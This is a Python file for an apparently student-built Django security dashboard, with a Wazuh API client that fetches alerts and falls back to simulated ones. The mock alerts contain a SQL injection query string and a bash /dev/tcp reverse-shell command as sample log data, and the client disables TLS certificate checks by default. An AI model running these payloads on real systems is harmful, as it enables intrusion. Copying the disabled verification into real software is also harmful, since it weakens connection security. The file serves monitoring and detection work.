import requests
import urllib3
import logging
from typing import Optional, List, Dict
from django.utils import timezone
from datetime import datetime, timedelta

logger = logging.getLogger('pfe_platform')
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

class WazuhAPIClient:
    """Client API pour communiquer avec le Wazuh Manager"""
    
    def __init__(self, url: str, user: str, password: str, verify_ssl: bool = False):
        self.url = url.rstrip('/')
        self.user = user
        self.password = password
        self.verify_ssl = verify_ssl
        self.token: Optional[str] = None
        
    def login(self) -> bool:
        """S'authentifie auprès du Wazuh Manager pour obtenir un token JWT"""
        try:
            auth_url = f"{self.url}/security/user/authenticate"
            # Wazuh API supporte l'auth Basic pour générer le token JWT
            response = requests.get(
                auth_url,
                auth=(self.user, self.password),
                verify=self.verify_ssl,
                timeout=10
            )
            if response.status_code == 200:
                self.token = response.json().get('data', {}).get('token')
                return True
            logger.error(f"Wazuh auth failed with status code {response.status_code}")
            return False
        except Exception as e:
            logger.error(f"Error connecting to Wazuh API during login: {e}")
            return False
            
    def get_alerts(self, limit: int = 20, level_min: int = 3) -> List[Dict]:
        """Récupère les alertes de sécurité récentes. Retourne des alertes simulées si l'API est injoignable."""
        if not self.token and not self.login():
            logger.warning("Wazuh API unreachable. Using simulated Wazuh alerts for development.")
            return self._get_mock_alerts()
            
        try:
            headers = {
                'Authorization': f'Bearer {self.token}',
                'Content-Type': 'application/json'
            }
            # Paramètres de filtre d'alertes
            params = {
                'limit': limit,
                'sort': '-timestamp',
                'q': f'rule.level>={level_min}'
            }
            # Appeler l'API Wazuh pour récupérer les alertes (/security/audit ou index alerts)
            # Dans Wazuh, les alertes sont généralement lues via Elasticsearch/OpenSearch ou un wrapper d'API spécifique
            # endpoint d'API standard Wazuh: GET /alerts
            alert_url = f"{self.url}/alerts"
            response = requests.get(
                alert_url,
                headers=headers,
                params=params,
                verify=self.verify_ssl,
                timeout=10
            )
            
            if response.status_code == 200:
                return response.json().get('data', {}).get('affected_items', [])
                
            return self._get_mock_alerts()
        except Exception as e:
            logger.error(f"Error fetching Wazuh alerts: {e}")
            return self._get_mock_alerts()

    def _get_mock_alerts(self) -> List[Dict]:
        """Génère des alertes simulées réalistes pour le développement sous Windows"""
        now = timezone.now()
        return [
            {
                'id': 'wazuh-alert-1001',
                'rule': {'id': 100201, 'level': 10, 'description': 'SQL Injection attempt detected on web application'},
                'agent': {'id': '001', 'name': 'ubuntu-target-vm1'},
                'full_log': 'GET /products/search?q=1%27%20OR%201%3D1-- HTTP/1.1\nHost: 192.168.122.20:3000\nUser-Agent: sqlmap/1.7.12\nCookie: session=xyz',
                'timestamp': (now - timedelta(minutes=5)).isoformat()
            },
            {
                'id': 'wazuh-alert-1002',
                'rule': {'id': 5716, 'level': 5, 'description': 'SSHD authentication failed - invalid password'},
                'agent': {'id': '001', 'name': 'ubuntu-target-vm1'},
                'full_log': 'Jul  3 01:20:15 Target sshd[8493]: Failed password for invalid user admin from 192.168.122.10 port 49283 ssh2',
                'timestamp': (now - timedelta(minutes=15)).isoformat()
            },
            {
                'id': 'wazuh-alert-1003',
                'rule': {'id': 100302, 'level': 8, 'description': 'Directory scan / brute force attempts'},
                'agent': {'id': '001', 'name': 'ubuntu-target-vm1'},
                'full_log': 'nginx: 192.168.122.10 - - [03/Jul/2026:01:21:40] "GET /wp-admin HTTP/1.1" 404 153 "-" "Mozilla/5.0"',
                'timestamp': (now - timedelta(minutes=25)).isoformat()
            },
            {
                'id': 'wazuh-alert-1004',
                'rule': {'id': 100405, 'level': 12, 'description': 'Reverse shell executed on target'},
                'agent': {'id': '001', 'name': 'ubuntu-target-vm1'},
                'full_log': 'ossec: Agent monitor: Process bash -i >& /dev/tcp/192.168.122.10/4444 launched by user www-data',
                'timestamp': (now - timedelta(minutes=45)).isoformat()
            },
            {
                'id': 'wazuh-alert-1005',
                'rule': {'id': 5402, 'level': 3, 'description': 'Successful user login via SSH'},
                'agent': {'id': '002', 'name': 'wazuh-manager-vm2'},
                'full_log': 'Jul  3 00:45:10 Wazuh sshd[1204]: Accepted password for wazuh-wui from 192.168.122.10 port 51042 ssh2',
                'timestamp': (now - timedelta(hours=1)).isoformat()
            }
        ]
